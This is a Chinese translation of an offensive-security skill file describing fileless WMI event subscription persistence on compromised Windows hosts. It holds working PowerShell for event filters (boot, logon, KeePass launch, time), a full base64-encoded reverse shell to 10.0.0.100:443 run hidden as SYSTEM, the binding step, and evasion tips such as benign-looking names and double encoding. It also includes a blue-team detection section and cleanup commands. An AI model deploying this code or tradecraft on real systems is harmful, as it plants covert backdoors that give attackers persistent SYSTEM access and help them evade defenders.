---
name: wmi-event-subscriptions
title: WMI 事件订阅（持久化）
description: 在被入侵的 Windows 系统上使用 WMI（Windows Management Instrumentation）事件订阅建立高度隐蔽、无文件的持久化。创建恶意的事件过滤器、事件消费者与 FilterToConsumer 绑定，以在系统事件（启动、用户登录、进程创建或时间间隔）触发时执行 Payload（反弹 Shell、Beacon、键盘记录器）。该持久化可经受重启，并规避 Autoruns、基于文件的 AV 与标准 EDR 扫描。
platforms: [all]
severity_hint: 按实际影响评估（原难度：expert）
tags: [wmi, persistence, fileless-malware, red-teaming, powershell, defense-evasion, living-off-the-land]
source: https://github.com/akashrpatil/awesome-offensive-security-skills/blob/main/skills/red-teaming/persistence/wmi-event-subscriptions/SKILL.md
license: Apache-2.0
author: CyberSkills-Elite
---

# WMI 事件订阅（持久化）

## 使用场景
- 当你在 Windows 目标上拥有高权限（本地管理员或 SYSTEM），需要一个能经受重启、同时规避标准 Autoruns 与计划任务枚举的持久化机制时。
- 当标准持久化机制（注册表 Run 键、计划任务）被 EDR 密切监控，你需要更深入操作系统底层时。
- 当需要执行完全存储在 WMI 仓库（`C:\Windows\System32\wbem\Repository\OBJECTS.DATA`）中、位于传统文件系统之外的"无文件"Payload 时。
- 当需要把 Payload 附加到条件触发器上时 —— 例如仅在用户打开 `keepass.exe` 或 `chrome.exe` 时启动键盘记录器。

**何时不要使用**：初始访问的 Payload 投递请使用 `phishing-payload-generation`。基于注册表的持久化请使用标准 Run 键技术。更简单但噪声更大的基于服务的持久化请使用计划任务。

## 前置条件
- 对目标 Windows 主机拥有管理员或 SYSTEM 级访问权限
- PowerShell 执行能力（不在受限语言模式下）
- 理解用于自定义触发器的 WQL（WMI Query Language）
- 已准备好可执行的暂存 Payload（反弹 Shell、C2 Beacon）

## 工作流程

### 阶段 1：理解 WMI 持久化三要素

```text
# WMI 事件订阅需要三个相互关联的组件，均存储在
# WMI 仓库（C:\Windows\System32\wbem\Repository）中：

# 1. 事件过滤器（__EventFilter）：
#    一个 WQL 查询，定义要监控什么系统事件。
#    可以理解为："监视 [条件] 发生的确切时刻。"
#    示例："系统启动后运行时间超过 3 分钟时触发。"

# 2. 事件消费者（CommandLineEventConsumer 或 ActiveScriptEventConsumer）：
#    当过滤器条件满足时要执行的恶意动作。
#    可以理解为："触发时，运行这个隐藏的 PowerShell Beacon。"
#    类型：
#      - CommandLineEventConsumer → 执行命令行（最常见）
#      - ActiveScriptEventConsumer → 内联执行 VBScript/JScript
#      - LogFileEventConsumer → 写入日志（适合暂存）
#      - SMTPEventConsumer → 发送邮件（攻击中罕见）

# 3. FilterToConsumerBinding（__FilterToConsumerBinding）：
#    将特定过滤器与特定消费者"联姻"的链接。
#    没有该绑定，过滤器在监视、消费者在等待，但
#    没有任何东西把它们连接起来。正是它激活了持久化。
```

### 阶段 2：构造事件过滤器（触发器）

```powershell
# 在目标上的高权限 PowerShell 会话中执行。

# === 触发器选项 A：系统启动（启动后 3-5 分钟） ===
# 理由：等待网络栈完全初始化后再进行 C2 回连。
$FilterName = "CoreTelemetryMonitor"
$StartupQuery = @"
SELECT * FROM __InstanceModificationEvent WITHIN 60 
WHERE TargetInstance ISA 'Win32_PerfFormattedData_PerfOS_System' 
AND TargetInstance.SystemUpTime >= 240 
AND TargetInstance.SystemUpTime < 325
"@

$FilterArgs = @{
    Name            = $FilterName
    EventNamespace  = "root\cimv2"
    QueryLanguage   = "WQL"
    Query           = $StartupQuery
}
$Filter = Set-WmiInstance -Namespace root\subscription -Class __EventFilter -Arguments $FilterArgs

# === 触发器选项 B：用户登录事件 ===
$LogonQuery = "SELECT * FROM __InstanceCreationEvent WITHIN 15 WHERE TargetInstance ISA 'Win32_LogonSession' AND TargetInstance.LogonType = 2"

# === 触发器选项 C：特定进程启动（例如 KeePass 打开时） ===
$ProcessQuery = "SELECT * FROM Win32_ProcessStartTrace WHERE ProcessName = 'keepass.exe'"

# === 触发器选项 D：基于时间（每天凌晨 2:00） ===
$TimeQuery = "SELECT * FROM __InstanceModificationEvent WITHIN 60 WHERE TargetInstance ISA 'Win32_LocalTime' AND TargetInstance.Hour = 2 AND TargetInstance.Minute = 0"
```

### 阶段 3：构造事件消费者（Payload）

```powershell
# 消费者定义过滤器触发时执行什么。
# Payload 以 NT AUTHORITY\SYSTEM 身份运行 —— 最高权限。

# === 选项 A：CommandLineEventConsumer（最常见） ===
# 使用 Base64 编码的隐藏 PowerShell 反弹 Shell
$ConsumerName = "CoreTelemetryLogger"

# 生成 Payload（示例：编码后的 PowerShell 反弹 Shell）
# 实际使用中，请使用你的 C2 框架的 stager（Cobalt Strike、Sliver 等）
$RawPayload = '$c=New-Object Net.Sockets.TCPClient("10.0.0.100",443);$s=$c.GetStream();[byte[]]$b=0..65535|%{0};while(($i=$s.Read($b,0,$b.Length))-ne 0){$d=(New-Object Text.ASCIIEncoding).GetString($b,0,$i);$r=(iex $d 2>&1|Out-String);$r2=$r+"PS "+(pwd).Path+"> ";$sb=([text.encoding]::ASCII).GetBytes($r2);$s.Write($sb,0,$sb.Length);$s.Flush()};$c.Close()'
$EncodedPayload = [Convert]::ToBase64String([Text.Encoding]::Unicode.GetBytes($RawPayload))
$CommandLine = "powershell.exe -w hidden -nop -enc $EncodedPayload"

$ConsumerArgs = @{
    Name                = $ConsumerName
    CommandLineTemplate  = $CommandLine
}
$Consumer = Set-WmiInstance -Namespace root\subscription -Class CommandLineEventConsumer -Arguments $ConsumerArgs

# === 选项 B：ActiveScriptEventConsumer（VBScript —— 更隐蔽） ===
$VBPayload = @"
Set objShell = CreateObject("WScript.Shell")
objShell.Run "powershell.exe -w hidden -nop -enc $EncodedPayload", 0, False
"@
$ScriptConsumerArgs = @{
    Name             = "UpdateServiceHandler"
    ScriptingEngine  = "VBScript"
    ScriptText       = $VBPayload
}
# $ScriptConsumer = Set-WmiInstance -Namespace root\subscription -Class ActiveScriptEventConsumer -Arguments $ScriptConsumerArgs
```

### 阶段 4：将过滤器绑定到消费者（激活持久化）

```powershell
# 绑定是激活步骤 —— 没有它，什么都不会触发。

$BindArgs = @{
    Filter   = $Filter
    Consumer = $Consumer
}
$Binding = Set-WmiInstance -Namespace root\subscription -Class __FilterToConsumerBinding -Arguments $BindArgs

Write-Host "[+] WMI 持久化已成功建立。" -ForegroundColor Green
Write-Host "[+] 过滤器：$FilterName → 消费者：$ConsumerName" -ForegroundColor Green
Write-Host "[+] 下次触发激活时，Payload 将以 SYSTEM 身份执行。" -ForegroundColor Green
```

### 阶段 5：验证与 OPSEC

```powershell
# === 验证持久化已创建 ===

# 1. 列出所有事件过滤器
Get-WmiObject -Namespace root\subscription -Class __EventFilter |
  Select-Object Name, Query | Format-Table -AutoSize

# 2. 列出所有事件消费者
Get-WmiObject -Namespace root\subscription -Class CommandLineEventConsumer |
  Select-Object Name, CommandLineTemplate | Format-Table -AutoSize

# 3. 列出所有绑定
Get-WmiObject -Namespace root\subscription -Class __FilterToConsumerBinding |
  Select-Object @{N='Filter';E={$_.Filter.Split('"')[1]}},
                @{N='Consumer';E={$_.Consumer.Split('"')[1]}} |
  Format-Table -AutoSize

# === OPSEC 考量 ===
# - 使用听起来无害的名称："WindowsUpdateMonitor"、"TelemetryService"
# - 避免在 CommandLineTemplate 中出现攻击性工具名称
# - 对 Payload 使用双重编码或加密
# - 考虑使用 ActiveScriptEventConsumer，因为它较少被监控
# - 让触发时间与正常系统活动重合
```

### 阶段 6：清理（对 OPSEC 至关重要）

```powershell
# 行动结束时，你必须移除全部三个组件。
# 留下它们会制造取证证据和未来被入侵的隐患。

# 首先移除绑定
Get-WmiObject -Namespace root\subscription -Class __FilterToConsumerBinding `
  -Filter "Filter=""__EventFilter.Name='$FilterName'""" | Remove-WmiObject

# 移除消费者
Get-WmiObject -Namespace root\subscription -Class CommandLineEventConsumer `
  -Filter "Name='$ConsumerName'" | Remove-WmiObject

# 移除过滤器
Get-WmiObject -Namespace root\subscription -Class __EventFilter `
  -Filter "Name='$FilterName'" | Remove-WmiObject

Write-Host "[+] WMI 持久化产物已清理。" -ForegroundColor Yellow
```

#### 决策点 🔀
```mermaid
flowchart TD
    A[获得高权限 - Admin/SYSTEM] --> B[决定触发条件]
    B -->|启动/开机| C[编写监控 SystemUpTime 的 WQL 查询]
    B -->|用户登录| D[编写监控 Win32_LogonSession 的 WQL 查询]
    B -->|进程启动| E[编写监控 Win32_ProcessStartTrace 的 WQL 查询]
    B -->|基于时间| F[编写监控 Win32_LocalTime 的 WQL 查询]
    C --> G[在 root\subscription 命名空间中创建 __EventFilter]
    D --> G
    E --> G
    F --> G
    G --> H[创建带编码 Payload 的 CommandLineEventConsumer]
    H --> I[创建 __FilterToConsumerBinding 将过滤器链接到消费者]
    I --> J[验证 —— 列出全部三个组件]
    J --> K{触发条件是否触发且 Payload 以 SYSTEM 执行？}
    K -->|是| L[持久化已确认 —— 记录并继续]
    K -->|否| M[调试：检查 WQL 语法、命名空间、事件日志中的错误]
    M --> G
    L --> N[行动结束时：移除过滤器 + 消费者 + 绑定]
```

## 🔵 蓝队检测与防御

### 检测方法
- **Sysmon 事件 ID 19（检测到 WmiEventFilter 活动）**：捕获新 WMI 事件过滤器的创建。对 `root\subscription` 中任何新的 `__EventFilter` 告警。
- **Sysmon 事件 ID 20（检测到 WmiEventConsumer 活动）**：捕获事件消费者的创建。特别针对 `CommandLineEventConsumer` 与 `ActiveScriptEventConsumer` 类型告警。
- **Sysmon 事件 ID 21（检测到 WmiEventConsumerToFilter 活动）**：捕获绑定创建。这是最后的激活步骤。
- **PowerShell 脚本块日志（事件 ID 4104）**：当 `CommandLineEventConsumer` 执行其 Payload 时，PowerShell 会对 Base64 内容去混淆。无论 AMSI 状态如何，这都会被脚本块日志捕获。
- **WMI 仓库解析**：`Get-WMIObject` 或 PyWMIPersistenceFinder 等工具可以枚举端点上的所有活动订阅。
- **Sysinternals Autoruns**：`Autoruns64.exe` 中的 "WMI" 选项卡会原生显示所有执行 shell 命令的 WMI 事件消费者。

### 预防
- **限制 WMI 访问**：使用 GPO 限制谁可以创建永久 WMI 订阅。遵循最小权限原则。
- **AppLocker/WDAC**：对非特权用户将 PowerShell 限制为 ConstrainedLanguage 模式，阻止 `Set-WmiInstance` 滥用。
- **部署 Sysmon**：部署配置为专门监控事件 ID 19、20、21 及任何 `root\subscription` 命名空间变更的 Sysmon。
- **定期审计**：定期枚举 `root\subscription`，查找非预期的过滤器、消费者与绑定。

## 关键概念
| 概念 | 描述 |
|---------|-------------|
| WMI（Windows Management Instrumentation） | Microsoft 的操作系统管理框架，通过 CIM（Common Information Model）提供深度管理控制与查询能力 |
| WQL（WMI Query Language） | 用于查询 WMI 数据库的类 SQL 语法。用于定义事件过滤器的触发条件（例如 `SELECT * FROM Win32_ProcessStartTrace`） |
| __EventFilter | 定义持久化何时触发的 WMI 类。包含监控特定系统事件的 WQL 查询 |
| CommandLineEventConsumer | 定义触发时执行什么的 WMI 类。以 SYSTEM 身份启动命令行进程（通常是隐藏的 PowerShell） |
| ActiveScriptEventConsumer | 另一种消费者，内联执行 VBScript/JScript。由于不直接派生新进程，因此更隐蔽 |
| __FilterToConsumerBinding | 将特定过滤器链接到特定消费者、激活持久化机制的 WMI 类 |
| Fileless Malware（无文件恶意软件） | 在 RAM 中运行或利用内置操作系统工具（PowerShell、WMI）、避免将可执行文件落盘的攻击方法 |
| OBJECTS.DATA | 存储所有 WMI 类实例的 WMI 仓库文件。WMI 持久化就存放在这里，位于标准文件系统之外 |

## 输出格式
```
红队战术报告：WMI 事件订阅持久化
=============================================================
目标主机：SRV-DC01.corp.local
权限级别：NT AUTHORITY\SYSTEM（通过 PrintSpoofer 提升）
MITRE ATT&CK：T1546.003（Event Triggered Execution: WMI Event Subscription）

实施：
  事件过滤器："CoreTelemetryMonitor"
    触发器：系统运行时间在 240-325 秒之间（启动后 4-5 分钟）
    命名空间：root\cimv2
   
  事件消费者："CoreTelemetryLogger"（CommandLineEventConsumer）
    Payload：指向 10.0.0.100:443 的隐藏 PowerShell 反弹 Shell
    执行上下文：SYSTEM
   
  绑定：CoreTelemetryMonitor → CoreTelemetryLogger（活动）

验证：
  重启目标主机 → 4 分钟后收到反弹 Shell
  Payload 以 NT AUTHORITY\SYSTEM 身份执行
  CrowdStrike Falcon 未产生告警（测试时）
 
OPSEC 备注：
  - 组件以合法 Windows 遥测服务命名
  - Payload 双重编码以规避静态分析
  - 触发窗口（240-325 秒）避免与启动脚本冲突

清理状态：行动结束后已移除全部三个组件
```


- 使用链式攻击路径进行横向移动与权限提升。


## 📚 共享资源
> 关于适用于所有漏洞类别的跨领域方法论，请参阅：
> - [`_shared/references/elite-chaining-strategy.md`](../_shared/references/elite-chaining-strategy.md) — 漏洞利用链方法论与高赏金链式组合模式
> - [`_shared/references/elite-report-writing.md`](../_shared/references/elite-report-writing.md) — 面向 HackerOne 优化的报告写作、CWE 快速参考
> - [`_shared/references/real-world-bounties.md`](../_shared/references/real-world-bounties.md) — 按漏洞类别整理的已披露真实赏金案例

## 参考资料
- MITRE ATT&CK：[Event Triggered Execution: WMI Event Subscription](https://attack.mitre.org/techniques/T1546/003/)
- SpecterOps：[Threat Hunting with WMI Event Subscriptions](https://posts.specterops.io/threat-hunting-with-wmi-event-subscriptions-10cd27546a36)
- FireEye/Mandiant：[WMI: Offense, Defense, and Forensics](https://www.mandiant.com/resources/blog/windows-management-instrumentation-wmi-offense-defense-and-forensics)
- Microsoft：[WMI Event Subscription Reference](https://docs.microsoft.com/en-us/windows/win32/wmisdk/monitoring-events)

---

> 来源：[awesome-offensive-security-skills](https://github.com/akashrpatil/awesome-offensive-security-skills/blob/main/skills/red-teaming/persistence/wmi-event-subscriptions/SKILL.md)
> 作者：CyberSkills-Elite；许可证：Apache-2.0
> 本文件为中文逐句翻译；代码块、命令、Payload、URL 与专有名词保持原文，结构未做删改。
